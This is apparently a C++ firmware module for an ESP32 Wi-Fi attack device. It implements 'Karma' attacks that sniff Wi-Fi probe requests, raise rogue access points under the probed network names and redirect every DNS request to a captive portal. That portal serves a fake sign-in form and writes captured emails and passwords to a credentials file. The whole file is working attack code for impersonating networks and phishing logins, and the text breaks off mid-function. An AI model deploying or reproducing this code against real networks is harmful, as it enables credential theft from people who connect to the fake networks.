#pragma once
// Karma - FAITHFUL port of V1 Karma (karmaAttack/startScanKarma/drawMenuKarma/
// startAPWithSSIDKarma), Auto Karma (startAutoKarma/loopAutoKarma/displayAPStatus)
// and Karma Spear (karmaSpear/spDeploy). Three modes behind a small selector.
// Screens are pixel-exact to V1:
//  - Sniff: green "Start Sniff" bar; red "Stop Sniff" bar + numbered SSID list +
//    coloured count badge top-right; captured-SSID pick list (navy/green rows).
//    Sniff hops channels {1,6,11} every 333 ms (V1 hopKarmaChannel), not mono-ch.
//  - AP attack: SSID centered y=25, "Left Time:" y=45, "Connected Client:" y=65,
//    "Stop" at (33,110); then "Karma Successful!!!" / " Karma Failed..." at y=H/2;
//    then V1 confirmPopup("Save <ssid> ?") -> saveSSIDToFile (/evil/probes.txt).
//  - Auto: red "Stop Auto" bar + animated "Waiting for probe..."; deploy screen
//    SSID y=10, "Left Time:" y=30, "Connected Client:" y=50, "Stop" at (50,H-10).
//  - Spear: target list from /evil/KarmaList.txt; V1 AUTO mode by default (cycles
//    every target, prev/next wrap), p/space hold (freeze countdown) + resume auto,
//    a adds+persists a target. Deploy window = BARE AP (no portal). On a hit: hold
//    the success screen ~2.5 s, tear the bare AP down, then stand a portal on the
//    winning SSID (V1 createCaptivePortal). Manual (ENTER-from-list) prev/next does
//    NOT wrap - it drops back to the list at either end.
// Device-agnostic: Display/Nav/Storage/radio only. V1 Auto & Spear deploy a BARE AP
// (no DNS/WebServer, no portal page, no AP-MAC randomization) - the hit is pure
// station association. The captive portal (manual Karma Attack, and Spear's post-hit
// page) serves the CONFIGURED page (config "portal_file") and honours the portal AP
// password ("portal_pass") like Evil Twin / the standalone captive portal.
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <cstring>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/wifi_bands.h"   // dual-band probe sniffing (5GHz on C5; 2.4-only elsewhere)
#include "../../core/storage.h"
#include "../../core/theme.h"
#include "../portal/text_input.h"   // shared on-device text entry (V1 getUserInput)
#include "../../core/layout.h"      // responsive layout helpers (lay::px/body/title)
#include "../../core/marquee.h"     // shared focused-row SSID marquee (unified AP-list scroll)

namespace evil {
namespace karma_detail {

// ---- probe sniffer shared state (promiscuous callback has no user ctx) ----
static constexpr int kMaxSsids = 120;   // V1 MAX_SSIDS_Karma class; bounds heap
static char          (*g_ssids)[33] = nullptr;   // lazy: calloc in enter(), free in exit() (~4K)
static volatile int  g_count = 0;
static volatile bool g_sniffing = false;
// Auto Karma: latest fresh probe + a one-shot "new" flag.
static char          g_lastSsid[33] = {0};
static char          g_lastDeployed[33] = {0};
static volatile bool g_newSsid = false;
static bool          g_autoMode = false;   // true = auto sniffer, false = list sniffer

inline bool parseProbe(const uint8_t* frame, uint16_t sigLen, char* out) {
  if (frame[0] != 0x40) return false;          // Probe Request
  if (sigLen < 27) return false;               // too short for SSID IE (PR #122)
  uint8_t len = frame[25];
  if (len < 1 || len > 32) return false;
  if (sigLen < (uint16_t)(26 + len)) return false;
  memcpy(out, &frame[26], len);
  out[len] = '\0';
  if (strlen(out) == 0 || strspn(out, " ") == strlen(out)) return false;  // blank
  return true;
}

// V1 KarmaAutoWhitelist: SSID patterns (case-insensitive, '*'/'?' wildcards) that
// Karma must never attack (your own networks). Loaded from config at enter().
static char         g_whitelist[16][33];
static volatile int g_wlCount = 0;

// V1 wildcardMatchCI: '*' matches any run, '?' one char, case-insensitive.
inline bool wildcardMatchCI(const char* pat, const char* str) {
  const char* star = nullptr; const char* ss = str;
  while (*str) {
    char pc = *pat, sc = *str;
    if (pc >= 'A' && pc <= 'Z') pc += 32;
    if (sc >= 'A' && sc <= 'Z') sc += 32;
    if (*pat == '?' || (pc == sc && *pat)) { pat++; str++; }
    else if (*pat == '*') { star = pat++; ss = str; }
    else if (star) { pat = star + 1; str = ++ss; }
    else return false;
  }
  while (*pat == '*') pat++;
  return *pat == '\0';
}

inline bool isWhitelisted(const char* ssid) {
  for (int i = 0; i < g_wlCount; ++i)
    if (wildcardMatchCI(g_whitelist[i], ssid)) return true;
  return false;
}

// V1 packetSnifferKarma: accumulate unique probed SSIDs into the list.
inline void snifferList(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!g_sniffing || type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
  char ssid[33];
  if (!parseProbe(p->payload, p->rx_ctrl.sig_len, ssid)) return;
  if (isWhitelisted(ssid)) return;   // V1: never attack whitelisted SSIDs
  if (!g_ssids) return;              // lazy buffer down: bail
  for (int i = 0; i < g_count; ++i) if (strcmp(g_ssids[i], ssid) == 0) return;
  if (g_count < kMaxSsids) {
    strncpy(g_ssids[g_count], ssid, 32); g_ssids[g_count][32] = '\0';
    g_count = g_count + 1;
  }
}

// V1 autoKarmaPacketSniffer: latch the most recent fresh probe for auto-deploy.
inline void snifferAuto(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!g_sniffing || type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
  char ssid[33];
  if (!parseProbe(p->payload, p->rx_ctrl.sig_len, ssid)) return;
  if (isWhitelisted(ssid)) return;   // V1: never attack whitelisted SSIDs
  if (strcmp(ssid, g_lastDeployed) == 0) return;   // skip already-deployed
  strncpy(g_lastSsid, ssid, 32); g_lastSsid[32] = '\0';
  g_newSsid = true;
}

// ---- captive portal (same contract as Evil Twin) ----
static WebServer*  g_server = nullptr;
static DNSServer   g_dns;
static String      g_portalFile = "/evil/sites/normal.html";
static String      g_clonedSSID;

inline void saveCredentials(const String& email, const String& password,
                            const String& ssid) {
  fs::File f = storage().open("/evil/credentials.txt", "a");
  if (!f) return;
  String portal = g_portalFile.length() > 12 ? g_portalFile.substring(12) : g_portalFile;
  f.println("-- Email -- \n" + email);
  f.println("-- Password -- \n" + password);
  f.println("-- Portal -- \n" + portal);
  f.println("-- SSID -- \n" + ssid);
  f.println("------------------");
  f.close();
  Serial.println(" !!! Credentials " + email + ":" + password + " saved !!! ");
}

// V1 saveSSIDToFile(): append the probed SSID to /evil/probes.txt, de-duplicated.
inline void saveProbeSsid(const String& ssid) {
  bool exists = false;
  storage().forEachLine("/evil/probes.txt", [&](const String& line) {
    String t = line; t.trim();
    if (t == ssid) { exists = true; return false; }   // stop early on a match
    return true;
  });
  if (!exists) storage().appendLine("/evil/probes.txt", ssid);
}

inline void servePortal() {
  fs::File f = storage().open(g_portalFile.c_str(), "r", false);
  if (f) { g_server->streamFile(f, "text/html"); f.close(); }
  else   { g_server->send(200, "text/html",
            "<html><body><h3>Sign in</h3><form method=POST action=/>"
            "<input name=email><input name=password type=password>"
            "<input type=submit></form></body></html>"); }
}
inline void handleRoot() {
  String e = g_server->arg("email"), p = g_server->arg("password");
  if (e.length() && p.length()) { saveCredentials(e, p, g_clonedSSID);
    g_server->send(200, "text/plain", "Credentials Saved"); }
  else servePortal();
}
inline void handleNotFound() { servePortal(); }

inline void startPortal(const String& ssid) {
  g_clonedSSID = ssid;
  // V1 readConfigFile: serve the configured portal page and honour the configured
  // portal AP password (keys match the V2 captive portal: KEY_SITE="portal_file",
  // KEY_PORTAL_PASS="portal_pass"; WPA2 when >= 8 chars, else an open AP). The AP
  // SSID is the probed/target SSID (ssid arg), not from config.
  g_portalFile = storage().cfgStr("portal_file", "/evil/sites/normal.html");
  String pass  = storage().cfgStr("portal_pass", "");
  WiFi.mode(WIFI_MODE_AP);
  // random locally-administered AP MAC per deploy (V1 setRandomMAC_APKarma)
  uint8_t mac[6]; mac[0] = 0x02;
  for (int i = 1; i < 6; ++i) mac[i] = (uint8_t)esp_random();
  esp_wifi_set_mac(WIFI_IF_AP, mac);
  // V1 getSelectedPortalIP: honour the "Captive IP" toggle (portal_ip_sel): 1 => 172.0.0.1,
  // else 192.168.4.1. Was hardcoded 192.168.4.1 so a 172-mode selection was ignored here.
  IPAddress ip = storage().cfgInt("portal_ip_sel", 0) == 1 ? IPAddress(172, 0, 0, 1)
                                                           : IPAddress(192, 168, 4, 1);
  WiFi.softAPConfig(ip, ip, IPAddress(255, 255, 255, 0));
  if (pass.length() >= 8) WiFi.softAP(ssid.c_str(), pass.c_str(), 1, false, 15);
  else                    WiFi.softAP(ssid.c_str(), nullptr, 1, false, 15);
  static WebServer s_srv(80);
  g_server = &s_srv;
  static bool s_routes = false;
  if (!s_routes) { s_srv.on("/", HTTP_GET, handleRoot);
    s_srv.on("/", HTTP_POST, handleRoot); s_srv.onNotFound(handleNotFound);
    s_routes = true; }
  s_srv.begin();
  g_dns.start(53, "*", WiFi.softAPIP());
  Serial.println("Karma AP: " + ssid);
}
inline void stopPortal() {
  g_dns.stop();
  if (g_server) g_server->stop();
  WiFi.softAPdisconnect(true);
}
inline void pump() { g_dns.processNextRequest(); if (g_server) g_server->handleClient(); }

// V1 Auto (activateAPForAutoKarma) and Spear (spDeploy) deploy a BARE softAP:
// they declare a LOCAL DNSServer/WebServer that is never begin()'d or given
// routes, so during the deploy window NO portal page is served, NO DNS captive
// redirect runs and NO credentials are captured - the hit is pure station
// association (softAPgetStationNum>0). V1 also never randomizes the AP MAC here
// (setRandomMAC_APKarma has zero call sites) and uses captivePortalPassword
// directly: open AP when empty, else WPA with no minimum-length check. Mirror
// that exactly. Password source is the V2 config key portal_pass (the store is an
// intentional multi-device refactor; the open-vs-WPA gate matches V1).
inline void startBareAP(const String& ssid) {
  String pass = storage().cfgStr("portal_pass", "");
  WiFi.mode(WIFI_MODE_AP);
  if (pass.length() == 0) WiFi.softAP(ssid.c_str(), nullptr,       1, false, 15);
  else                    WiFi.softAP(ssid.c_str(), pass.c_str(),  1, false, 15);
  Serial.println("Karma AP: " + ssid);
}
inline void stopBareAP() { WiFi.softAPdisconnect(true); }

}  // namespace karma_detail

class KarmaModule : public Module {
 public:
  KarmaModule() = default;
  KarmaModule(int mode, const char* nm) : launchMode_(mode), altName_(nm) {}
  const char* name() const override { return altName_ ? altName_ : "Karma Attack"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 45; }  // spear/portal headroom
  // Split-entry support: a registry instance may force one V1 menu row straight
  // into a mode (0=Attack/manual-AP, 1=Auto, 2=Spear). -1 keeps the V2 selector.
  int         launchMode_ = -1;
  const char* altName_    = nullptr;

  bool enter(Context& ctx) override {
    ctx.display.beginBuffer(8);   // flicker-free list; off-screen 8bpp canvas before WiFi
    radio().acquire(Radio::WIFI);
    karma_detail::g_ssids = (char(*)[33])calloc(karma_detail::kMaxSsids, 33);
    if (!karma_detail::g_ssids) { ctx.display.endBuffer(); radio().release(); return false; }
    WiFi.disconnect();
    state_ = SELECT; menuSel_ = 0; dirty_ = true;
    karma_detail::g_count = 0; karma_detail::g_sniffing = false;
    karma_detail::g_newSsid = false;
    karma_detail::g_lastDeployed[0] = '\0';
    loadWhitelist();   // V1 KarmaAutoWhitelist: SSIDs we must not attack
    if      (launchMode_ == 0) enterSniff(ctx);   // Karma Attack (manual AP)
    else if (launchMode_ == 1) enterAuto(ctx);    // Karma Auto
    else if (launchMode_ == 2) enterSpear(ctx);   // Karma Spear
    return true;
  }

  Tick loop(Context& ctx) override {
    switch (state_) {
      case SELECT:     return runSelect(ctx);
      case SNIFF_START:return runSniffStart(ctx);
      case SNIFF:      return runSniff(ctx);
      case PICK:       return runPick(ctx);
      case AP_ATTACK:  return runApAttack(ctx);
      case RESULT:     return runResult(ctx);
      case AUTO_WAIT:  return runAutoWait(ctx);
      case AUTO_DEPLOY:return runAutoDeploy(ctx);
      case SAVE_ASK:   return runSaveAsk(ctx);
      case SPEAR_LIST: return runSpearList(ctx);
      case SPEAR_DEPLOY:return runSpearDeploy(ctx);
      case SPEAR_ADD:  return runSpearAdd(ctx);
      case SPEAR_SUCCESS:return runSpearSuccess(ctx);
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    (void)ctx;
    karma_detail::g_sniffing = false;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    { char (*tmp)[33] = karma_detail::g_ssids; karma_detail::g_ssids = nullptr; karma_detail::g_count = 0; free(tmp); }
    karma_detail::stopPortal();
    WiFi.disconnect(true, false);
    radio().release();
    ctx.display.endBuffer();
  }

 private:
  // V1 readConfigFile: parse "KarmaAutoWhitelist=A,B,pa*tern" into the detail store.
  void loadWhitelist() {
    karma_detail::g_wlCount = 0;
    String wl = storage().cfgStr("KarmaAutoWhitelist", "");
    int start = 0;
    while (start < (int)wl.length() && karma_detail::g_wlCount < 16) {
      int comma = wl.indexOf(',', start);
      if (comma < 0) comma = wl.length();
      String s = wl.substring(start, comma); s.trim();
      if (s.length()) {
        strncpy(karma_detail::g_whitelist[karma_detail::g_wlCount], s.c_str(), 32);
        karma_detail::g_whitelist[karma_detail::g_wlCount][32] = '\0';
        karma_detail::g_wlCount++;
      }
      start = comma + 1;
    }
  }

  enum State { SELECT, SNIFF_START, SNIFF, PICK, AP_ATTACK, RESULT, SAVE_ASK,
               AUTO_WAIT, AUTO_DEPLOY, SPEAR_LIST, SPEAR_DEPLOY,
               SPEAR_ADD, SPEAR_SUCCESS };
  static constexpr int kSnifRows = 9;    // V1 maxMenuDisplay
  static constexpr int kPickRows = 12;   // V1 maxMenuDisplayKarma
  static constexpr uint32_t kAutoApMs = 15000;  // V1 autoKarmaAPDuration
  static constexpr uint32_t kManualApMs = 60000; // V1 scanTimeKarma = 60s
  static constexpr uint32_t kHopMs = 333;        // V1 karmaChannelInterval

  // ================= mode selector =================
  Tick runSelect(Context& ctx) {
    if (launchMode_ >= 0) return Tick::DONE;   // split entry: exit, never show selector
    static const char* kItems[3] = {"Karma Auto", "Karma Sniff", "Karma Spear"};
    switch (ctx.nav) {
      case Nav::BACK: return Tick::DONE;
      case Nav::UP:   menuSel_ = (menuSel_ + 2) % 3; dirty_ = true; break;
      case Nav::DOWN: menuSel_ = (menuSel_ + 1) % 3; dirty_ = true; break;
      case Nav::SELECT:
        if      (menuSel_ == 0) enterAuto(ctx);
        else if (menuSel_ == 1) enterSniff(ctx);
        else                    enterSpear(ctx);
        return Tick::CONTINUE;
      default: break;
    }
    if (dirty_) {
      Display& d = ctx.display;
      d.clear(theme().menuBg);
      d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
      const int lh = d.fontHeight();   // V1 12px row pitch at size 1.5
      for (int i = 0; i < 3; ++i) {
        bool f = (i == menuSel_);
        if (f) { d.fillRect(0, i * lh, d.width(), lh, theme().menuSelBg);
                 d.setText(theme().menuTextFocus, theme().menuSelBg, lay::title(d)); }
        else     d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
        d.text(lay::px(d, 5), i * lh, kItems[i]);
      }
      d.flush();
      dirty_ = false;
    }
    return Tick::CONTINUE;
  }

  void beginPromiscuous(bool autoMode) {
    WiFi.mode(WIFI_STA);   // promiscuous needs STA (we may be returning from AP)
    karma_detail::g_count = 0;
    karma_detail::g_newSsid = false;
    karma_detail::g_autoMode = autoMode;
    karma_detail::g_sniffing = true;
    esp_wifi_set_promiscuous(true);
    bands::ensureDualBand();   // let the probe-sniffer hop reach 5GHz on the C5 (no-op elsewhere)
    esp_wifi_set_promiscuous_rx_cb(autoMode ? &karma_detail::snifferAuto
                                            : &karma_detail::snifferList);
  }

  // ================= Karma Sniff (manual) =================
  void enterSniff(Context& ctx) {
    state_ = SNIFF_START; dirty_ = true;
    // drawStartButtonKarma: green "Start Sniff" bar.
    Display& d = ctx.display;
    d.clear(color::Black);
    d.fillRect(0, d.height() - lay::px(d, 30), d.width(), lay::px(d, 30), color::Green);
    d.setText(color::Black, color::Green, lay::title(d));
    d.text(d.width() / 2 - lay::px(d, 24), d.height() - lay::px(d, 20), "Start Sniff");
    d.flush();
  }
  Tick runSniffStart(Context& ctx) {
    if (ctx.nav == Nav::BACK)   { state_ = SELECT; dirty_ = true; return Tick::CONTINUE; }
    if (ctx.nav == Nav::SELECT) {
      beginPromiscuous(false);
      lastHop_ = 0; hopIdx_ = 0;   // V1 hopKarmaChannel: hop {1,6,11} while sniffing
      lastCount_ = -1; state_ = SNIFF; dirty_ = true;
      Display& d = ctx.display;  // drawStopButtonKarma: red bar
      d.clear(color::Black);
      d.fillRect(0, d.height() - lay::px(d, 27), d.width(), lay::px(d, 27), color::Red);
      d.setText(color::White, color::Red, lay::title(d));
      d.text(d.width() / 2 - lay::px(d, 60), d.height() - lay::px(d, 20), "Stop Sniff");
      d.flush();
    }
    return Tick::CONTINUE;
  }
  Tick runSniff(Context& ctx) {
    if (ctx.nav == Nav::BACK || ctx.nav == Nav::SELECT) {   // stop
      karma_detail::g_sniffing = false;
      esp_wifi_set_promiscuous(false);
      esp_wifi_set_promiscuous_rx_cb(nullptr);
      capCount_ = karma_detail::g_count;
      if (capCount_ > 0) { state_ = PICK; pickSel_ = 0; pickTop_ = 0; dirty_ = true; }
      else { state_ = SELECT; dirty_ = true; }
      return Tick::CONTINUE;
    }
    // V1 ScanningKarma: hop {1,6,11} every karmaChannelInterval so probes on any
    // of the three common channels are captured (promiscuous is single-channel).
    uint32_t now = millis();
    if (now - lastHop_ > kHopMs) { lastHop_ = now;
#if defined(EVIL_DUALBAND)
      hopIdx_ = (hopIdx_ + 1) % bands::kHopCount; esp_wifi_set_channel(bands::at(hopIdx_), WIFI_SECOND_CHAN_NONE); }   // 2.4 + 5GHz probe sniffing on the C5
#else
      static const int ch[3] = {1, 6, 11};
      hopIdx_ = (hopIdx_ + 1) % 3; esp_wifi_set_channel(ch[hopIdx_], WIFI_SECOND_CHAN_NONE); }
#endif
    int c = karma_detail::g_count;
    if (c != lastCount_) { lastCount_ = c; drawSniffList(ctx, c); }
    return Tick::CONTINUE;
  }
  // V1 updateDisplayWithSSIDKarma: numbered list + coloured count badge.
  void drawSniffList(Context& ctx, int count) {
    Display& d = ctx.display;
    const int W = d.width();
    d.fillRect(0, 0, W, d.height() - lay::px(d, 27), color::Black);
    if (count == 0) {
      d.setText(color::White, color::Black, lay::title(d));
      d.text(lay::px(d, 8), d.height() / 2 - lay::px(d, 10), "Waiting for probe...");
    }
    int startIdx = count - kSnifRows; if (startIdx < 0) startIdx = 0;
    d.setText(color::White, color::Black, lay::title(d));
    const int lh = d.fontHeight();   // V1 12px row pitch at size 1.5
    for (int i = startIdx; i < count && i < karma_detail::kMaxSsids; ++i) {
      int row = i - startIdx;
      char line[40];
      char t[23]; strncpy(t, karma_detail::g_ssids[i], 22); t[22] = '\0';
      snprintf(line, sizeof(line), "%d.%s", i + 1, t);
      int mc = (d.width() - lay::px(d, 5)) / 6; if (mc > 0 && (int)strlen(line) > mc) line[mc] = 0;   // AWOK Mini: cut the numbered SSID row to the drawable width
      d.text(lay::px(d, 5), row * lh, line);
    }
    // count badge top-right (colour by magnitude)
    Color badge; int bw;
    if (count <= 9)            { badge = 0x03E0; bw = lay::px(d, 11); }   // TFT_DARKGREEN
    else if (count <= 99)      { badge = 0x03E0; bw = lay::px(d, 22); }
    else if (count < karma_detail::kMaxSsids * 7 / 10) { badge = color::Orange; bw = lay::px(d, 33); }
    else                       { badge = color::Red; bw = lay::px(d, 33); }
    d.fillRect(W - bw, 0, bw, lay::px(d, 15), badge);
    d.setText(color::White, badge, lay::title(d));
    char cb[8];
    if (count == karma_detail::kMaxSsids) snprintf(cb, sizeof(cb), "MAX");
    else snprintf(cb, sizeof(cb), "%d", count);
    d.text(W - bw + lay::px(d, 2), lay::px(d, 3), cb);
    d.flush();
  }

  // ================= captured-SSID pick list (drawMenuKarma) =================
  Tick runPick(Context& ctx) {
    switch (ctx.nav) {
      case Nav::BACK: state_ = SELECT; dirty_ = true; return Tick::CONTINUE;
      case Nav::UP:   pickSel_ = (pickSel_ - 1 + capCount_) % capCount_; dirty_ = true; break;
      case Nav::DOWN: pickSel_ = (pickSel_ + 1) % capCount_; dirty_ = true; break;
      case Nav::SELECT:
        startManualAp(ctx, karma_detail::g_ssids[pickSel_]);
        return Tick::CONTINUE;
      default: break;
    }
    if (dirty_) { drawPick(ctx); dirty_ = false; }
    else if (mq_.advance(ctx.display, focW_, focSz_)) dirty_ = true;   // scroll the focused captured SSID via a normal redraw
    return Tick::CONTINUE;
  }
  void drawPick(Context& ctx) {
    Display& d = ctx.display;
    d.clear(theme().menuBg);
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    const int lh = d.fontHeight();   // V1 12px row pitch at size 1.5
    pickTop_ = max(0, min(pickSel_, capCount_ - kPickRows));
    for (int i = 0; i < kPickRows; ++i) {
      int idx = pickTop_ + i; if (idx >= capCount_) break;
      bool f = (idx == pickSel_);
      if (f) { d.fillRect(0, i * lh, d.width(), lh, theme().menuSelBg);
               d.setText(theme().menuTextFocus, theme().menuSelBg, lay::title(d)); }
      else     d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
      char nm[33]; strncpy(nm, karma_detail::g_ssids[idx], 32); nm[32] = 0;
      if (f) {   // scroll the focused captured SSID when it overflows (unified AP-list marquee)
        mq_.setFocus((uint32_t)idx, nm);
        char vbuf[64]; mq_.visible(d, vbuf, sizeof vbuf, d.width(), lay::title(d));
        d.setText(theme().menuTextFocus, theme().menuSelBg, lay::title(d));
        d.text(0, i * lh + lay::px(d, 1), vbuf);
        focW_ = d.width(); focSz_ = lay::title(d);
      } else {
        int mc = d.width() / 6; if (mc > 0 && (int)strlen(nm) > mc) nm[mc] = 0;   // AWOK Mini: cut long SSID to width
        d.text(0, i * lh + lay::px(d, 1), nm);
      }
    }
    d.flush();
  }

  // ================= manual AP attack (startAPWithSSIDKarma) =================
  void startManualAp(Context& ctx, const char* ssid) {
    apSsid_ = ssid;
    karma_detail::startPortal(apSsid_);
    apStart_ = millis(); apClients_ = 0;
    ctx.display.clear(color::Black);
    apInit_ = false;
    state_ = AP_ATTACK;
  }
  Tick runApAttack(Context& ctx) {
    karma_detail::pump();
    if (ctx.nav == Nav::BACK || ctx.nav == Nav::SELECT) { endManualAp(ctx); return Tick::CONTINUE; }
    Display& d = ctx.display;
    int remain = (int)(kManualApMs / 1000) - (int)((millis() - apStart_) / 1000);
    apClients_ = WiFi.softAPgetStationNum();
    d.fillRect(0, lay::px(d, 20), d.width(), lay::px(d, 60), color::Black);
    d.setText(color::White, color::Black, lay::title(d));
    d.text((d.width() - lay::px(d, 12) * (int)strlen(apSsid_.c_str())) / 2, lay::px(d, 25), apSsid_.c_str());
    char l[32];
    snprintf(l, sizeof(l), "Left Time: %d s", remain < 0 ? 0 : remain); d.text(lay::px(d, 10), lay::px(d, 45), l);
    snprintf(l, sizeof(l), "Connected Client: %d", apClients_);          d.text(lay::px(d, 10), lay::px(d, 65), l);
    d.text(lay::px(d, 33), lay::px(d, 110), "Stop");
    d.flush();
    if (remain <= 0) endManualAp(ctx);
    return Tick::CONTINUE;
  }
  void endManualAp(Context& ctx) {
    Display& d = ctx.display;
    d.clear(color::Black);
    d.setText(color::White, color::Black, lay::title(d));
    d.text(lay::px(d, 15), d.height() / 2, apClients_ > 0 ? "Karma Successful!!!" : " Karma Failed...");
    d.flush();
    karma_detail::stopPortal();
    WiFi.mode(WIFI_STA);
    // V1: hold the result ~2 s, then confirmPopup("Save <ssid> ?") -> probes.txt.
    askAt_ = millis() + 2000; askDrawn_ = false; state_ = SAVE_ASK;
  }
  Tick runResult(Context& ctx) {
    if (millis() >= resultUntil_) { state_ = SELECT; dirty_ = true; }
    return Tick::CONTINUE;
  }
  // V1 startAPWithSSIDKarma tail: after the attack, offer to save the SSID.
  Tick runSaveAsk(Context& ctx) {
    if (millis() < askAt_) return Tick::CONTINUE;         // keep the result screen up
    if (!askDrawn_) { drawConfirm(ctx, "Save " + apSsid_ + " ?"); askDrawn_ = true; return Tick::CONTINUE; }
    bool yes = (ctx.key == 'y') || ctx.nav == Nav::SELECT || ctx.nav == Nav::LEFT;  // LEFT=Y (V1 Y-left), RIGHT/other=N
    bool no  = (ctx.key == 'n') || ctx.nav == Nav::BACK;
    if (yes) karma_detail::saveProbeSsid(apSsid_);
    if (yes || no) { state_ = SELECT; dirty_ = true; }
    return Tick::CONTINUE;
  }
  // V1 confirmPopup: centered message + green "Y" (60,110) / red "N" (W-60,110).
  void drawConfirm(Context& ctx, const String& msg) {
    Display& d = ctx.display;
    d.clear(color::Black);
    d.setText(color::White, color::Black, lay::title(d));
    int w = (int)msg.length() * lay::px(d, 9);
    d.text((d.width() - w) / 2, d.height() / 2, msg.c_str());
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 60), lay::px(d, 110), "Y");
    d.setText(color::Red, color::Black, lay::title(d));   d.text(d.width() - lay::px(d, 60), lay::px(d, 110), "N");
    d.flush();
  }

  // ================= Auto Karma =================
  void enterAuto(Context& ctx) {
    beginPromiscuous(true);
    karma_detail::g_lastDeployed[0] = '\0';
    lastHop_ = 0; hopIdx_ = 0; waitDrawn_ = false; dotState_ = 0; lastDot_ = 0;
    state_ = AUTO_WAIT; ctx.display.clear(color::Black);
  }
  Tick runAutoWait(Context& ctx) {
    if (ctx.nav == Nav::BACK || ctx.nav == Nav::SELECT) { state_ = SELECT; dirty_ = true; return Tick::CONTINUE; }
    uint32_t now = millis();
    if (now - lastHop_ > kHopMs) { lastHop_ = now;
#if defined(EVIL_DUALBAND)
      hopIdx_ = (hopIdx_ + 1) % bands::kHopCount; esp_wifi_set_channel(bands::at(hopIdx_), WIFI_SECOND_CHAN_NONE); }   // 2.4 + 5GHz probe sniffing on the C5
#else
      static const int ch[3] = {1, 6, 11};
      hopIdx_ = (hopIdx_ + 1) % 3; esp_wifi_set_channel(ch[hopIdx_], WIFI_SECOND_CHAN_NONE); }
#endif
    if (karma_detail::g_newSsid) {
      karma_detail::g_newSsid = false;
      apSsid_ = karma_detail::g_lastSsid;
      startAutoDeploy(ctx);
      return Tick::CONTINUE;
    }
    drawWaiting(ctx);
    return Tick::CONTINUE;
  }
  // V1 displayWaitingForProbe: red "Stop Auto" bar + animated dots.
  void drawWaiting(Context& ctx) {
    Display& d = ctx.display;
    if (!waitDrawn_) {
      d.clear(color::Black);
      d.fillRect(0, d.height() - lay::px(d, 30), d.width(), lay::px(d, 60), color::Red);
      d.setText(color::White, color::Red, lay::title(d));
      d.text(d.width() / 2 - lay::px(d, 54), d.height() - lay::px(d, 20), "Stop Auto");
      d.setText(color::White, color::Black, lay::title(d));
      d.text(lay::px(d, 5), d.height() / 2 - lay::px(d, 20), "Waiting for probe");
      d.flush();
      waitDrawn_ = true;
    }
    uint32_t now = millis();
    if (now - lastDot_ > 1000) { lastDot_ = now; dotState_ = (dotState_ + 1) % 4;
      d.setText(color::White, color::Black, lay::title(d));
      int x = d.textWidth("Waiting for probe "), y = d.height() / 2 - lay::px(d, 20);  // V1: no +5 margin
      d.fillRect(x, y, d.textWidth("..."), d.fontHeight(), color::Black);
      char dots[5] = {0}; for (int i = 0; i < dotState_; ++i) dots[i] = '.';
      d.text(x, y, dots); d.flush();
    }
  }
  void startAutoDeploy(Context& ctx) {
    // pause sniffing while an AP is up (softAP + promiscuous don't mix well)
    karma_detail::g_sniffing = false;
    esp_wifi_set_promiscuous(false);
    karma_detail::startBareAP(apSsid_);   // V1 Auto: bare AP, no portal, no MAC rand
    apStart_ = millis(); apInit_ = false;
    state_ = AUTO_DEPLOY; ctx.display.clear(color::Black);
  }
  Tick runAutoDeploy(Context& ctx) {
    // V1 activateAPForAutoKarma: kp(KEY_ENTER) only cancels THIS AP - it clears the
    // dedup (memset lastDeployedSSID, so the same probe may redeploy) and returns to
    // loopAutoKarma, which KEEPS hunting. It does NOT stop Auto Karma (that is the
    // ENTER in the waiting screen). Mirror skip-and-continue, not quit.
    if (ctx.nav == Nav::BACK || ctx.nav == Nav::SELECT) {
      karma_detail::stopBareAP();
      karma_detail::g_lastDeployed[0] = '\0';   // V1 memset(lastDeployedSSID)
      beginPromiscuous(true);                    // resume sniffing
      waitDrawn_ = false; state_ = AUTO_WAIT; ctx.display.clear(color::Black);
      return Tick::CONTINUE;
    }
    int clients = WiFi.softAPgetStationNum();
    if (clients > 0) {   // success
      Display& d = ctx.display; d.clear(color::Black);
      d.setText(color::White, color::Black, lay::title(d));
      d.text(lay::px(d, 5), lay::px(d, 32), "Karma Successfull !!!");
      d.text(lay::px(d, 5), lay::px(d, 48), (String("On : ") + apSsid_).c_str());
      d.flush();
      karma_detail::stopBareAP(); WiFi.mode(WIFI_STA);
      resultUntil_ = millis() + 7000; state_ = RESULT; return Tick::CONTINUE;  // V1 delay(7000)
    }
    drawAutoStatus(ctx, clients);
    if (millis() - apStart_ >= kAutoApMs) {   // timeout -> next probe
      strncpy(karma_detail::g_lastDeployed, apSsid_.c_str(), 32);
      karma_detail::stopBareAP();
      beginPromiscuous(true);        // resume sniffing
      waitDrawn_ = false; state_ = AUTO_WAIT; ctx.display.clear(color::Black);
    }
    return Tick::CONTINUE;
  }
  // V1 displayAPStatus: SSID y=10, Left Time y=30, Connected Client y=50, Stop.
  void drawAutoStatus(Context& ctx, int clients) {
    Display& d = ctx.display;
    int remain = (int)(kAutoApMs / 1000) - (int)((millis() - apStart_) / 1000);
    if (!apInit_) {
      d.clear(color::Black);
      d.setText(color::White, color::Black, lay::title(d));
      d.text(lay::px(d, 5), lay::px(d, 10), apSsid_.c_str());
      d.text(lay::px(d, 5), lay::px(d, 30), "Left Time: ");
      d.text(lay::px(d, 5), lay::px(d, 50), "Connected Client: ");
      d.text(lay::px(d, 50), d.height() - lay::px(d, 10), "Stop");
      apInit_ = true;
    }
    d.setText(color::White, color::Black, lay::title(d));
    int tx = d.textWidth("Left Time: ");
